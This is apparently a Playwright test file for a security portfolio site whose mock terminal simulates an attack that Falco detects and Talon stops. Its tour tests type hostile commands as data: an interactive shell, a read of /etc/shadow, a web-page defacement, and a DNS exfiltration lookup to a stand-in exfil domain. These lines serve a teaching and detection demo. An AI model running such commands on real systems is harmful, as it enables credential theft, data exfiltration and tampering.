import { type ConsoleMessage, type Page, expect, test } from "@playwright/test";
import { diagramProblems } from "./diagram-check";

/**
 * Fails the test on any CSP or Trusted Types violation and on any script error. Network errors
 * for /api are expected in the offline tests (there is no API behind the static server) and are
 * the only console errors tolerated.
 */
function guardConsole(page: Page): string[] {
  const problems: string[] = [];
  const expected = [/Failed to load resource.*404/, /EventSource's response has a MIME type/];
  page.on("console", (msg: ConsoleMessage) => {
    const text = msg.text();
    if (/Content Security Policy|Trusted Type|Refused to/i.test(text)) problems.push(`csp: ${text}`);
    else if (msg.type() === "error" && !expected.some((r) => r.test(text))) problems.push(`console: ${text}`);
  });
  page.on("pageerror", (err) => problems.push(`pageerror: ${err.message}`));
  return problems;
}

/** Every request the page made to the in-page mock (`?mock=1` never reaches the network). */
async function mockCalls(page: Page): Promise<string[]> {
  return page.evaluate(() => (window as unknown as { sdpMock: { calls: string[] } }).sdpMock.calls.slice());
}

/** Appends a wide fallback font to the page's stylesheet as it is served (see the credibility tests). */
async function wideFonts(page: Page) {
  const wide = '\n* { font-family: "DejaVu Sans", Verdana, sans-serif !important; letter-spacing: 0.03em !important; }\ncode, pre, kbd, samp, .term, .chip, .facts--mono, .btn--small, .brand { font-family: "DejaVu Sans Mono", monospace !important; }\n';
  await page.route(/\/assets\/styles-[^/]*\.css$/, async (route) => {
    const res = await route.fetch();
    await route.fulfill({ response: res, body: (await res.text()) + wide });
  });
}

/**
 * The hero shows no provenance data (ADR 0035, amended 2026-10-04): its copy has no commit, digest,
 * cosign or Rekor, and nothing in it (the evidence card included, which shows the attacked pod's own
 * image) names the api or web image or the commit they were built from. Nor does it link to #verify:
 * the owner moved that link to the footer, with the panel last on the page.
 */
async function hasNoProvenance(page: Page) {
  const hero = page.locator("#top");
  const copy = hero.locator(".hero__copy");
  await expect(hero.locator("#verify-strip, .vstrip, .vimage, .verify-panel")).toHaveCount(0);
  await expect(copy).not.toContainText(/sha256:|cosign|Rekor|provenance|signed in CI/i);
  await expect(copy.locator('a[href*="/commit/"], a[href*="sigstore"], a[href*="/actions/runs/"], button.copy')).toHaveCount(0);
  // serve.mjs's provenance: commit 0448cff…, api sha256:bbbb…, web sha256:1111….
  await expect(hero).not.toContainText(/0448cff|sha256:b{8}|sha256:1{8}|self-defending-portfolio\/(api|web)@/);
  await expect(hero.locator('a[href="#verify"]')).toHaveCount(0);
}

/**
 * The default view (ADR 0035, amendment 2026-10-13 b) is short: the palette, "This run", the
 * one-click cards, the console, the run history and the evidence sections are in Technical Mode. Most
 * tests read those panels, so they run as a visitor who switched Technical Mode on (stored, as
 * theme.ts reads it before first paint); a test of the default view itself carries the @default tag.
 */
test.beforeEach(async ({ page }, info) => {
  if (info.tags.includes("@default")) return;
  await page.addInitScript(() => {
    try {
      if (localStorage.getItem("tech") === null) localStorage.setItem("tech", "on");
    } catch {
      /* storage blocked */
    }
  });
});

/**
 * The page's sections in order (ADR 0035, amended 2026-10-05), as every build ships them: the console
 * is inside #attack.
 */
const PAGE_ORDER = ["top", "attack", "correlation", "how", "evidence", "posture", "verify"];

/**
 * "All activity, last 24 h" chosen before the page loads (ADR 0035, amendment "this session first"):
 * for the tests of the whole history, console, ticker and board, which this session's view leaves out.
 */
async function allActivity(page: Page) {
  await page.addInitScript(() => localStorage.setItem("sdp:scope", "all"));
}

/**
 * Every section starts open since 2026-10-17 (lib/folds.ts). A test that reads a panel's content still
 * stores "0" for each first, so it does not depend on the default: a stored choice wins over it.
 */
const FOLDABLE = ["correlation", "how", "evidence", "posture", "verify"];
async function openSections(page: Page) {
  // Only on a first load (no stored choice yet): a fold the test makes afterwards survives a reload,
  // so this does not fight the fold-mechanics tests.
  await page.addInitScript((ids) => {
    for (const id of ids) {
      try {
        if (localStorage.getItem("sdp:collapsed:" + id) === null) localStorage.setItem("sdp:collapsed:" + id, "0");
      } catch {
        /* storage blocked */
      }
    }
  }, FOLDABLE);
}

async function noHorizontalScroll(page: Page) {
  const [scroll, client] = await page.evaluate(() => [document.documentElement.scrollWidth, document.documentElement.clientWidth]);
  expect(scroll, "page must not scroll horizontally").toBeLessThanOrEqual(client);
}

/** Nothing inside `selector` reaches past the right edge (clipped by an overflow:hidden parent, say). */
async function nothingPastEdge(page: Page, selector: string) {
  const past = await page.locator(selector).evaluate((root) =>
    [...root.querySelectorAll("*")].filter((e) => e.getBoundingClientRect().width > 0 && e.getBoundingClientRect().right > document.documentElement.clientWidth + 1).map((e) => e.className),
  );
  expect(past, `${selector} must fit the screen`).toEqual([]);
}

test.describe("security headers", () => {
  test("index and assets carry the CSP and the right cache policy; /api is not served", async ({ request }) => {
    const index = await request.get("/");
    expect(index.status()).toBe(200);
    const csp = index.headers()["content-security-policy"];
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("script-src 'self'");
    expect(csp).toContain("connect-src 'self'");
    expect(csp).toContain("require-trusted-types-for 'script'");
    expect(csp).not.toContain("unsafe-inline");
    expect(index.headers()["cache-control"]).toBe("no-cache");
    expect(index.headers()["x-content-type-options"]).toBe("nosniff");

    const html = await index.text();
    expect(html).not.toMatch(/<script>(?!<\/script>)|<script\s+(?![^>]*\bsrc=)[^>]*>|\son\w+=|style=/i);
    const asset = /\/assets\/(main-[\w-]+\.js)/.exec(html)?.[1];
    expect(asset).toBeTruthy();
    const js = await request.get(`/assets/${asset}`);
    expect(js.status()).toBe(200);
    expect(js.headers()["cache-control"]).toBe("public, max-age=31536000, immutable");

    // A missing hashed asset (another release's, during a rollout) and a missing page are never
    // cacheable: a 404 with the immutable policy would be served by the CDN for a year.
    const missing = await request.get("/assets/main-NOTBUILT.js");
    expect(missing.status()).toBe(404);
    expect(missing.headers()["cache-control"]).toBe("no-store");
    const missingPage = await request.get("/no-such-page");
    expect(missingPage.status()).toBe(404);
    expect(missingPage.headers()["cache-control"]).toBe("no-store");

    const api = await request.get("/api/scenarios");
    expect(api.status()).toBe(404);
    expect(api.headers()["content-type"]).not.toContain("json");
  });
});

test.describe("production build has no placeholder copy (FIX 2)", () => {
  test("no TODO-CONTENT marker or dashed placeholder ships, real content stays", async ({ page, request }) => {
    await openSections(page);
    const html = await (await request.get("/")).text();
    expect(html).not.toContain("TODO-CONTENT");
    expect(html).not.toContain("data-todo-content");
    expect(html).not.toMatch(/\btodo-content\b/);
    await page.goto("/");
    // The real content that sat next to the placeholders is still there.
    await expect(page.getByRole("heading", { name: "Verify it yourself" })).toBeVisible();
    await expect(page.locator(".todo-content")).toHaveCount(0);
  });
});

test.describe("API offline (nothing behind /api)", () => {
  test("the portfolio renders and every live panel shows an offline state", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/");
    await expect(page.getByRole("heading", { level: 1, name: "Hubert Jabłoński" })).toBeVisible();
    await expect(page.getByText("Live posture is unavailable")).toBeVisible();
    await expect(page.getByText("The attack launcher is offline")).toBeVisible();
    await expect(page.locator("#timeline-conn")).toHaveAttribute("data-state", /reconnecting|offline/);
    await expect(page.locator("#mock-banner")).toBeHidden();
    await expect(page.getByRole("heading", { name: "Verify it yourself" })).toBeVisible();
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });
});

test.describe("layout (ADR 0035, amended 2026-10-05; ?mock=1)", () => {
  test("the attack, its response and the correlation come first; evidence, posture and verify close the page", async ({ page }) => {
    await page.goto("/?mock=1");
    await expect(page.locator("#correlation")).toBeVisible();
    expect(await page.evaluate(() => [...document.querySelectorAll("main > section")].map((el) => el.id))).toEqual(PAGE_ORDER);
    // The live run is part of the attack section, before the correlation.
    expect(await page.evaluate(() => document.querySelector("#attack #console") !== null)).toBe(true);
    // The navigation follows the page; the one link to #verify is the footer's.
    // The SIEM's section is linked while it is shown (UX stage 1).
    expect(await page.locator(".site-nav a").evaluateAll((as) => as.map((a) => a.getAttribute("href")))).toEqual(["#attack", "#correlation", "#how", "#evidence"]);
    await expect(page.locator('.site-nav a[href="#correlation"]')).toBeVisible();
    await expect(page.locator('a[href="#verify"]')).toHaveCount(1);
    await expect(page.locator('footer.site-footer a[href="#verify"]')).toHaveCount(1);
  });

  test("above the fold: at 1440x900 the whole hero drawing and its status line fit, the node panel's reserved space starts under them; at 390x844 the first nodes show, the two buttons share a row", async ({ page }) => {
    // Measured with the mock banner in the header (the live page has none, so it only has more room).
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.goto("/?mock=1");
    await expect(page.locator("#hero-stats .herostats__num")).toHaveCount(3);
    const desk = await page.evaluate(() => ({
      scrollY: window.scrollY,
      drawingBottom: (document.querySelector("#diagram .dg-wide svg") as SVGElement).getBoundingClientRect().bottom,
      slotTop: (document.querySelector("#diagram .np-slot") as HTMLElement).getBoundingClientRect().top,
      statusBottom: (document.getElementById("diagram-status") as HTMLElement).getBoundingClientRect().bottom,
    }));
    expect(desk.scrollY).toBe(0);
    expect(desk.statusBottom, "the diagram's status line is above the fold").toBeLessThanOrEqual(900);
    expect(desk.drawingBottom).toBeLessThanOrEqual(900);
    // The node panel's slot (always as tall as its tallest entry, so it never moves the page) begins
    // in view, right under the status line.
    expect(desk.slotTop).toBeGreaterThanOrEqual(desk.statusBottom);
    expect(desk.slotTop).toBeLessThan(900);
    await page.setViewportSize({ width: 390, height: 844 });
    await page.goto("/?mock=1");
    await expect(page.locator("#hero-stats .herostats__num")).toHaveCount(3);
    const phone = await page.evaluate(() => {
      const nodes = [...document.querySelectorAll(".dg-narrow .dg-node")].map((n) => n.getBoundingClientRect());
      const a = document.querySelector("#hero-cta") as HTMLElement;
      const b = document.querySelector(".hero__secondary") as HTMLElement;
      return {
        diagramTop: (document.getElementById("diagram") as HTMLElement).getBoundingClientRect().top,
        nodesInView: nodes.filter((r) => r.bottom <= 844 && r.height > 0).length,
        sameRow: Math.abs(a.getBoundingClientRect().top - b.getBoundingClientRect().top) < 4,
      };
    });
    expect(phone.diagramTop, "the diagram starts above the fold").toBeLessThan(844);
    expect(phone.nodesInView, "at least two nodes are visible without scrolling").toBeGreaterThanOrEqual(2);
    expect(phone.sameRow, "the primary button and Read the source share a row").toBe(true);
    await noHorizontalScroll(page);
  });

  test("page-height budgets with every section folded (mock build, the default view): desktop 1440 at most 3200 px, phone 390 at most 5200 px", { tag: "@default" }, async ({ page }) => {
    // ADR 0035 amendment 2026-10-12. Measured with the mock banner in place (the live page has none).
    // Since 2026-10-17 the sections start open; a visitor who folds them all gets this short page.
    await page.addInitScript((ids) => {
      for (const id of ids) localStorage.setItem("sdp:collapsed:" + id, "1");
    }, FOLDABLE);
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.goto("/?mock=1");
    await expect(page.locator("#hero-stats .herostats__num")).toHaveCount(3);
    await expect(page.locator("#terminal .term-start__btn")).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollHeight), "desktop").toBeLessThanOrEqual(3200);
    await page.setViewportSize({ width: 390, height: 844 });
    await page.goto("/?mock=1");
    await expect(page.locator("#terminal .term-start__btn")).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollHeight), "phone").toBeLessThanOrEqual(5200);
  });

  test("the diagram's nodes open the node panel: focus, Enter or Space shows a node's details in reserved space, a hover swaps them, × and Escape close; aria-expanded follows", async ({ page, isMobile }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    const svg = page.locator(isMobile ? ".dg-narrow svg" : ".dg-wide svg");
    await expect(svg).toHaveAttribute("role", "group");
    await expect(svg).toHaveAttribute("aria-labelledby", /title .*desc/);
    const panel = page.locator("#diagram .np-panel");
    const shown = page.locator('#diagram .np-item[data-on="true"]');
    await expect(panel).toHaveAttribute("data-open", "false");
    // The slot keeps its height whether a node's details show or not: the page never moves.
    const slotHeight = () => page.locator("#diagram .np-slot").evaluate((el) => el.getBoundingClientRect().height);
    const closedHeight = await slotHeight();
    expect(closedHeight).toBeGreaterThan(0);
    // Tab from the primary button reaches the first node (the secondary button is in between, and, where
    // the hero's card shows its map, the map's link to the terminal and its pause control); focus opens
    // its details.
    await page.locator("#hero-cta").focus();
    await page.keyboard.press("Tab");
    if (await page.locator(".hero-scene").isVisible()) {
      await page.keyboard.press("Tab");
      await expect(page.locator(".hero-scene .ascii-map__cap a")).toBeFocused();
      await page.keyboard.press("Tab");
      await expect(page.locator(".hero-scene .ascii-map__pause")).toBeFocused();
    }
    await page.keyboard.press("Tab");
    const first = svg.locator(".dg-node").first();
    await expect(first).toBeFocused();
    await expect(first).toHaveAttribute("role", "button");
    await page.keyboard.press("Enter");
    await expect(panel).toHaveAttribute("data-open", "true");
    await expect(panel).toBeVisible();
    await expect(first).toHaveAttribute("aria-expanded", "true");
    await expect(shown.locator(".np-title")).toContainText("Visitor");
    expect(await slotHeight()).toBe(closedHeight);
    // The box hugs the entry that shows, while the slot keeps the tallest entry's height: the visitor's
    // short entry sits in a box well short of the slot.
    const sizes = () =>
      page.locator("#diagram").evaluate((f) => {
        const hgt = (sel: string) => f.querySelector(sel)?.getBoundingClientRect().height ?? 0;
        return { box: hgt(".np-box"), item: hgt(".np-item[data-on='true']"), slot: hgt(".np-slot") };
      });
    await expect.poll(async () => { const z = await sizes(); return Math.abs(z.box - z.item) < 2 && z.box < z.slot - 20; }).toBe(true);
    await page.keyboard.press("Escape");
    await expect(panel).toHaveAttribute("data-open", "false");
    await expect(first).toHaveAttribute("aria-expanded", "false");
    // Space on another node shows its details, with a link into the repository.
    const falco = svg.locator('.dg-node[data-node="falco"]');
    await falco.focus();
    await page.keyboard.press("Space");
    await expect(shown).toContainText("Falco watches every syscall over eBPF");
    await expect(shown.locator('a[href*="/tree/main/cluster/infra/falco"]')).toHaveCount(1);
    await expect(falco).toHaveAttribute("aria-expanded", "true");
    await expect.poll(async () => { const z = await sizes(); return Math.abs(z.box - z.item) < 2; }).toBe(true);
    if (!isMobile) {
      // A mouse over another node crossfades to its details; leaving keeps them.
      await svg.locator('.dg-node[data-node="talon"]').hover();
      await expect(shown).toHaveAttribute("data-for", "talon");
      // Talon's role is this page's own "respond": the box takes its accent (styles.css, on the panel).
      await expect(panel).toHaveAttribute("data-role", "respond");
      // Polled: the accent crossfades (border-color 180 ms).
      const accent = () =>
        page.locator("#diagram").evaluate((f) => {
          const probe = document.createElement("i");
          probe.style.color = "var(--respond)";
          f.append(probe);
          const respond = getComputedStyle(probe).color;
          probe.remove();
          return getComputedStyle(f.querySelector(".np-box") as HTMLElement).borderLeftColor === respond;
        });
      await expect.poll(accent).toBe(true);
      await page.mouse.move(0, 0);
      await expect(shown).toHaveAttribute("data-for", "talon");
    }
    await page.locator("#diagram .np-close").click();
    await expect(panel).toHaveAttribute("data-open", "false");
    expect(await slotHeight()).toBe(closedHeight);
    expect(problems).toEqual([]);
  });

  test("the node panel slides and crossfades, and not at all under reduced motion", async ({ page }) => {
    const durations = () => page.locator("#diagram .np-panel").evaluate((el) => getComputedStyle(el).transitionDuration);
    await page.goto("/?mock=1");
    expect(await durations()).toMatch(/0\.24s/);
    await page.emulateMedia({ reducedMotion: "reduce" });
    await page.goto("/?mock=1");
    expect(await durations()).toMatch(/^0s(, 0s)*$/);
  });

  test("the tour advances through its steps from what the visitor really did (mock)", async ({ page, isMobile }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3");
    const bar = page.locator("#tour .tour");
    // The steps: in the panel beside the terminal, or (a phone) below it once the bar's toggle opens them.
    const tour = page.locator("#tour-steps");
    await expect(tour.locator(".tour__step")).toHaveCount(6);
    await expect(bar.locator(".tour__count")).toContainText("Step 1 of 6");
    // On a phone the tour is a folded bar above the terminal: the steps open on its toggle.
    if (isMobile) {
      await expect(bar).toHaveAttribute("data-layout", "bar");
      await expect(bar.locator(".tour__barstep .tour__bartitle")).toHaveText("Look around");
      await expect(tour).toBeHidden();
      await bar.getByRole("button", { name: "Show the steps" }).click();
      await expect(tour).toBeVisible();
      expect(await tour.evaluate((el) => el.closest("#tour-below") !== null)).toBe(true);
    } else {
      await expect(bar).toHaveAttribute("data-layout", "side");
      await expect(bar.locator(".tour__cost")).toHaveText("Uses two of your runs.");
    }
    await expect(tour.locator('.tour__step[data-current="true"] .tour__title')).toHaveText("Look around");
    // Step 1's button opens the terminal with `id` picked; Enter runs it and the step ticks.
    await tour.locator('.tour__step[data-current="true"] .tour__btn').click();
    const term = page.locator("#terminal");
    await expect(term.locator("#term-input")).toHaveValue("id");
    await term.locator("#term-input").press("Enter");
    await expect(term.locator(".term__out")).toContainText("uid=10001");
    await expect(tour.locator('.tour__step[data-done="true"]')).toHaveCount(1);
    await expect(bar.locator(".tour__count")).toContainText("Step 2 of 6");
    // Step 2 needs both the deface and the flag.
    await term.getByRole("button", { name: /^echo pwned>/ }).click();
    await expect(term.locator(".term__shop .browser")).toHaveAttribute("data-status", "defaced");
    await expect(tour.locator('.tour__step[data-done="true"]')).toHaveCount(1);
    await term.getByRole("button", { name: "cat /srv/shop/.flag" }).click();
    await expect(term.locator(".term__out")).toContainText(/SDP\{[0-9a-f]{16}\}/);
    await expect(tour.locator('.tour__step[data-done="true"]')).toHaveCount(2);
    await expect(tour.locator('.tour__step[data-current="true"] .tour__title')).toHaveText("Hide it in DNS");
    // Step 4 (getting caught) ticks from the shell being killed, out of order; step 3 stays current.
    await term.getByRole("button", { name: "sh -i", exact: true }).click();
    await expect(term.locator(".term__summary")).toBeVisible({ timeout: 15_000 });
    await expect(tour.locator('.tour__step[data-id="caught"]')).toHaveAttribute("data-done", "true");
    await expect(tour.locator('.tour__step[data-done="true"]')).toHaveCount(3);
    await expect(tour.locator('.tour__step[data-current="true"] .tour__title')).toHaveText("Hide it in DNS");
    await expect(bar.locator(".tour__count")).toContainText("Step 3 of 6");
    // The done step offers its way to the kill timeline; the notices name the detection and the answer.
    await expect(tour.locator('.tour__step[data-id="caught"]').getByRole("button", { name: "Watch the kill timeline" })).toBeVisible();
    await expect(tour.locator(".tour__notice--falco")).toContainText(/^Falco detected: .+ at \d\d:\d\d:\d\d CES?T\.$/);
    await expect(tour.locator(".tour__notice--talon")).toContainText(/^Talon deleted the pod at \d\d:\d\d:\d\d CES?T\.$/);
    // The diagram lit the answer and says so in words.
    await expect(page.locator("#diagram-status")).toContainText(/answered/);
    await expect(page.locator("#diagram-status")).toContainText("detected: Falco");
    // Skipping hides the tour and is remembered; showing it brings the progress back (derived, not stored).
    await (isMobile ? tour : bar).getByRole("button", { name: "Skip the tour" }).click();
    await expect(page.locator("#tour .tour--skipped")).toBeVisible();
    // The notices stay with a hidden tour (beside the terminal on a desktop).
    if (!isMobile) await expect(page.locator("#tour .tour--skipped .tour__notice--talon")).toHaveCount(1);
    await page.reload();
    await expect(page.locator("#tour .tour--skipped")).toBeVisible();
    await page.locator("#tour .tour--skipped .tour__btn").click();
    await expect(page.locator("#tour-steps .tour__step")).toHaveCount(6);
    expect(problems).toEqual([]);
  });

  test("'Get caught' ticks for any command Falco detects and Talon answers, not only sh -i: cat /etc/shadow (mock)", async ({ page, isMobile }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3");
    const bar = page.locator("#tour .tour");
    const tour = page.locator("#tour-steps");
    await expect(tour.locator(".tour__step")).toHaveCount(6);
    if (isMobile) await bar.getByRole("button", { name: "Show the steps" }).click();
    // Open the terminal from step 1, then get caught another way: the shadow file read.
    await tour.locator('.tour__step[data-current="true"] .tour__btn').click();
    const term = page.locator("#terminal");
    await expect(term.locator("#term-input")).toHaveValue("id");
    await term.getByRole("button", { name: "cat /etc/shadow", exact: true }).click();
    await expect(term.locator(".term__summary")).toBeVisible({ timeout: 15_000 });
    await expect(tour.locator('.tour__step[data-id="caught"]')).toHaveAttribute("data-done", "true");
    // Nothing else is ticked for it: the shadow file is not the flag, and no recon command ran.
    await expect(tour.locator('.tour__step[data-done="true"]')).toHaveCount(1);
    await expect(tour.locator('.tour__step[data-current="true"] .tour__title')).toHaveText("Look around");
    await expect(tour.locator(".tour__notice--talon")).toContainText(/^Talon deleted the pod at /);
    expect(problems).toEqual([]);
  });

  test("nothing scrolls the page but the visitor: steps completing, the SIEM's incident, Falco's alert and Talon's answer leave scrollY alone (desktop and phone)", async ({ page, isMobile }) => {
    test.setTimeout(60_000);
    const problems = guardConsole(page);
    await page.setViewportSize(isMobile ? { width: 390, height: 844 } : { width: 1440, height: 900 });
    // The SIEM files 9 s after the command (30 s at this speed): well past the page's settling window,
    // as live (1-3 min), so the phone's toast is for news and not for what a load lists.
    await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=30000");
    const bar = page.locator("#tour .tour");
    const tour = page.locator("#tour-steps");
    const term = page.locator("#terminal");
    // The visitor goes to the attack section themselves.
    await page.evaluate(() => document.getElementById("attack")?.scrollIntoView({ behavior: "instant" }));
    await page.waitForTimeout(200);
    if (isMobile) await bar.getByRole("button", { name: "Show the steps" }).click();
    // A click is the visitor's (Playwright scrolls a target into view to press it; a step's button
    // takes them to the terminal): scrollY is read once the page has answered the press, and must not
    // change while the page goes on answering.
    const y = () => page.evaluate(() => scrollY);
    await tour.locator('.tour__step[data-current="true"] .tour__btn').click();
    await expect(term.locator("#term-input")).toHaveValue("id");
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    await expect(term.locator(".term__grid")).toBeInViewport();
    await page.waitForTimeout(700);
    let y0 = await y();
    expect(y0).toBeGreaterThan(100);
    await term.locator("#term-input").press("Enter");
    await expect(tour.locator('.tour__step[data-done="true"]')).toHaveCount(1);
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    expect(await y()).toBe(y0);
    // The DNS exfil: the step ticks, the SIEM files its incident a moment later - a notice, not a jump.
    // On a phone the output and the "This run" rows sit above the chips the visitor presses, and the
    // browser's scroll anchoring moves scrollY to keep those chips still as the output grows: what must
    // hold there is the terminal's place in the document; on a desktop the number itself too.
    const termTop = () => term.evaluate((el) => Math.round(el.getBoundingClientRect().top + scrollY));
    const still = async (y: number, c: number) => {
      expect(await termTop()).toBe(c);
      if (!isMobile) expect(await page.evaluate(() => scrollY)).toBe(y);
    };
    await term.getByRole("button", { name: "nslookup sdp-<flag>.x.exfil.sdp.test." }).click();
    y0 = await y();
    let c0 = await termTop();
    await expect(tour.locator('.tour__step[data-id="hide"]')).toHaveAttribute("data-done", "true");
    const siem = tour.locator(".tour__notice--siem");
    await expect(siem).toHaveCount(1, { timeout: 25_000 });
    await expect(siem.locator(".tour__ntext")).toHaveText(/^The SIEM caught your DNS exfiltration \(first seen \d\d:\d\d:\d\d CES?T\)\.$/);
    await expect(siem.getByRole("link", { name: "Show in SIEM" })).toHaveAttribute("href", /^#incident-[0-9a-f]{16}$/);
    await expect(tour.locator('.tour__step[data-id="siem"]')).toHaveAttribute("data-done", "true");
    await still(y0, c0);
    // The notice list is polite and in the panel; nothing took the focus away from the terminal.
    await expect(tour.locator(".tour__notices")).toHaveAttribute("aria-live", isMobile ? "off" : "polite");
    expect(await page.evaluate(() => document.activeElement?.closest("#tour, #correlation") ?? null)).toBeNull();
    if (isMobile) {
      // One small toast says it on a phone, with its link, dismissable: the run's own (ui/runstatus.ts)
      // while the strip is out of view, else the tour's (role=status); never both.
      const toasts = page.locator(".tour-toast:not([hidden]), .run-toast:not([hidden])");
      await expect(toasts).toHaveCount(1);
      const toast = toasts.first();
      await expect(toast).toContainText(/The SIEM caught your DNS exfil/);
      await expect(toast.getByRole("link", { name: /Show in SIEM|Open it/ })).toBeVisible();
      if ((await toast.getAttribute("class"))?.includes("tour-toast")) await expect(toast).toHaveAttribute("role", "status");
      await toast.getByRole("button", { name: /Dismiss/ }).click();
      await expect(toast).toBeHidden();
      // The bar above the terminal has kept its height through all of it; the opened steps and the
      // notices are below the terminal.
      expect(await termTop()).toBe(c0);
      await expect(page.locator("#tour-below #tour-steps .tour__notice--siem")).toHaveCount(1);
    } else await expect(page.locator(".tour-toast")).toHaveCount(0);
    // Getting caught: Falco's alert and Talon's answer are notices too, and the summary does not pull the page.
    await term.getByRole("button", { name: "cat /etc/shadow" }).click();
    y0 = await y();
    c0 = await termTop();
    await expect(term.locator(".term__summary")).toBeVisible({ timeout: 15_000 });
    await expect(tour.locator(".tour__notice--talon")).toHaveCount(1);
    await expect(tour.locator(".tour__notice--falco")).toHaveCount(1);
    await page.waitForTimeout(300);
    await still(y0, c0);
    // Only the visitor's own press on "Show in SIEM" goes there: the section opens and the card is in view.
    await siem.getByRole("link", { name: "Show in SIEM" }).click();
    await expect(page.locator("#correlation .section__toggle")).toHaveAttribute("aria-expanded", "true");
    await expect(page.locator("#correlation .incident--own").first()).toBeInViewport();
    expect(problems).toEqual([]);
  });

  for (const wide of [false, true]) {
  test(`every step's button goes somewhere visible${wide ? " (1440x900: the wide stage)" : ""}: the terminal, this session's kill timeline, the live run, the SIEM's card; none offers a target that is gone`, async ({ page, isMobile }) => {
    test.skip(wide && isMobile, "the wide stage is a desktop layout");
    test.setTimeout(90_000);
    const problems = guardConsole(page);
    if (wide) await page.setViewportSize({ width: 1440, height: 900 });
    await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=3000");
    const bar = page.locator("#tour .tour");
    const steps = page.locator("#tour-steps");
    const term = page.locator("#terminal");
    const input = term.locator("#term-input");
    if (isMobile) await bar.getByRole("button", { name: "Show the steps" }).click();
    const current = (id: string) => steps.locator(`.tour__step[data-id="${id}"][data-current="true"]`);
    const run = async (cmd: string) => {
      await expect(input).toHaveValue(cmd);
      await expect(input).toBeEnabled({ timeout: 10_000 });
      await input.press("Enter");
    };
    // 1: the button opens the terminal with the command picked and the terminal in view.
    await page.evaluate(() => scrollTo(0, 0));
    await current("look").locator(".tour__btn").click();
    await expect(term.locator(".term__grid")).toBeInViewport();
    await run("id");
    await expect(steps.locator('.tour__step[data-id="look"]')).toHaveAttribute("data-done", "true");
    // 2: the deface, then the flag.
    await current("tamper").locator(".tour__btn").click();
    await run("echo pwned>/srv/shop/index.html;echo '{\"status\":\"defaced\"}'>/srv/shop/state.json");
    await expect(input).toBeEnabled({ timeout: 10_000 });
    await term.getByRole("button", { name: "cat /srv/shop/.flag" }).click();
    await expect(steps.locator('.tour__step[data-id="tamper"]')).toHaveAttribute("data-done", "true");
    // 3: the DNS trick.
    await current("hide").locator(".tour__btn").click();
    await run("nslookup sdp-<flag>.x.exfil.sdp.test.");
    await expect(steps.locator('.tour__step[data-id="hide"]')).toHaveAttribute("data-done", "true");
    // 4: the shell; caught; its done button shows this session's kill timeline.
    await current("caught").locator(".tour__btn").click();
    await run("sh -i");
    await expect(term.locator(".term__summary")).toBeVisible({ timeout: 15_000 });
    const watch = steps.locator('.tour__step[data-id="caught"]').getByRole("button", { name: "Watch the kill timeline" });
    await expect(watch).toBeVisible();
    await watch.click();
    await expect(term.locator(".thisrun__timelinewrap")).toBeFocused();
    await expect(term.locator(".thisrun__timelinewrap")).toBeInViewport();
    await expect(term.locator(".thisrun__timeline")).toContainText("Talon deleted the pod");
    // 5: side by side; "Watch it side by side" under it puts that run in the live-run console and goes there.
    await current("compare").getByRole("button", { name: "Launch side by side" }).click();
    await expect(steps.locator('.tour__step[data-id="compare"]')).toHaveAttribute("data-done", "true", { timeout: 20_000 });
    const show = steps.locator('.tour__step[data-id="compare"]').getByRole("button", { name: "Watch it side by side" });
    await expect(show).toBeVisible();
    await show.click();
    await expect(page.locator("#console-title")).toBeFocused();
    await expect(page.locator("#console-title")).toBeInViewport();
    await expect(page.locator("#console")).not.toHaveAttribute("data-state", "empty");
    await expect(page.locator("#console .console__run")).toHaveCount(1);
    // 6: the SIEM's incident; its button opens the correlation on the card.
    await expect(steps.locator('.tour__step[data-id="siem"]')).toHaveAttribute("data-done", "true", { timeout: 20_000 });
    // Any incident filed for the visitor's run ticks it (the caught shell's may come before the DNS trick's):
    // the link goes to that card. Once the DNS trick's is filed too, the board stops changing under the jump.
    await expect(steps.locator(".tour__notice--siem", { hasText: "DNS exfiltration" })).toHaveCount(1, { timeout: 20_000 });
    const toSiem = steps.locator('.tour__step[data-id="siem"]').getByRole("link", { name: "Show in SIEM" });
    const href = await toSiem.getAttribute("href");
    await toSiem.click();
    await expect(page.locator("#correlation .section__toggle")).toHaveAttribute("aria-expanded", "true");
    await expect(page.locator(href?.startsWith("#incident-") ? href : "#correlation .incident--own")).toBeInViewport();
    // Back on the start panel the session's timeline is gone, and so is the button that would show it.
    await term.getByRole("button", { name: "Run another session" }).click();
    await expect(term.locator(".term-start")).toBeVisible();
    await expect(steps.locator('.tour__step[data-id="caught"]').getByRole("button", { name: "Watch the kill timeline" })).toHaveCount(0);
    await expect(show).toBeVisible();
    expect(problems).toEqual([]);
  });
  }

  test("the default view walks the whole tour from the rail: each step's command chip, then step 5's button, its status and both pods in the rail; a blocked button says why", { tag: "@default" }, async ({ page, isMobile }) => {
    test.setTimeout(90_000);
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=3000");
    const steps = page.locator("#tour-steps");
    const term = page.locator("#terminal");
    const input = term.locator("#term-input");
    if (isMobile) await page.locator("#tour .tour").getByRole("button", { name: "Show the steps" }).click();
    const current = (id: string) => steps.locator(`.tour__step[data-id="${id}"][data-current="true"]`);
    const step = async (id: string, cmd: string) => {
      // The rail offers that command (the phone's bar has its button instead).
      if (!isMobile) await expect(current(id).locator(".tour__cmd code")).toHaveText(cmd, { timeout: 10_000 });
      // The last command sent (the session open from step 1 on).
      if (id !== "look") await expect(input).toHaveValue("", { timeout: 10_000 });
      await current(id).locator(".tour__btn").click();
      await expect(input).toHaveValue(cmd, { timeout: 10_000 });
      await expect(term.locator(".term__form")).toHaveAttribute("data-step", String(["look", "tamper", "hide", "caught"].indexOf(id) + 1));
      // The pick is filled in only once the last command is done, so Enter runs it.
      await expect(term.locator(".term__send")).toBeEnabled({ timeout: 10_000 });
